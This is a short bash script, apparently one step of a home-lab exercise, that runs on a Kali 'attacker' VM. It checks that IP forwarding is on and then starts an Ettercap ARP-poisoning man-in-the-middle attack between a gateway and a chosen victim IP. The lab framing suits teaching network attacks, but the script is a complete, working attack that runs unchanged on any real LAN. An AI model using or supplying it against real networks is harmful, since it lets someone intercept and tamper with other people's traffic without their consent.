#!/bin/bash
# Run on the ATTACKER VM to start ARP spoofing between the gateway (host)
# and the Victim VM, using the Ettercap already bundled in Kali.
#
# Usage:
#   sudo ./03_start_ettercap.sh <interface> <victim-ip> [gateway-ip]
#
# Example:
#   sudo ./03_start_ettercap.sh eth0 192.168.50.128
#
# Defaults to gateway 192.168.50.1 (the host, from the lab's VMnet1 setup)
# unless you pass a third argument to override it.

set -e

IFACE="$1"
VICTIM_IP="$2"
GATEWAY_IP="${3:-192.168.50.1}"

if [ -z "$IFACE" ] || [ -z "$VICTIM_IP" ]; then
  echo "Usage: sudo $0 <interface> <victim-ip> [gateway-ip]"
  echo "Run 02_find_interface.sh first if you don't know your interface name."
  exit 1
fi

echo "[*] Checking IP forwarding is enabled..."
if [ "$(cat /proc/sys/net/ipv4/ip_forward)" != "1" ]; then
  echo "[!] IP forwarding is OFF. Run 01_enable_ip_forwarding.sh first."
  exit 1
fi

echo "[*] Starting Ettercap ARP poisoning:"
echo "    Interface : $IFACE"
echo "    Gateway   : $GATEWAY_IP  (Target 1)"
echo "    Victim    : $VICTIM_IP   (Target 2)"
echo "[*] Press 'q' inside Ettercap to stop cleanly (restores real ARP entries)."
echo

sudo ettercap -T -i "$IFACE" -M arp:remote "/${GATEWAY_IP}//" "/${VICTIM_IP}//"
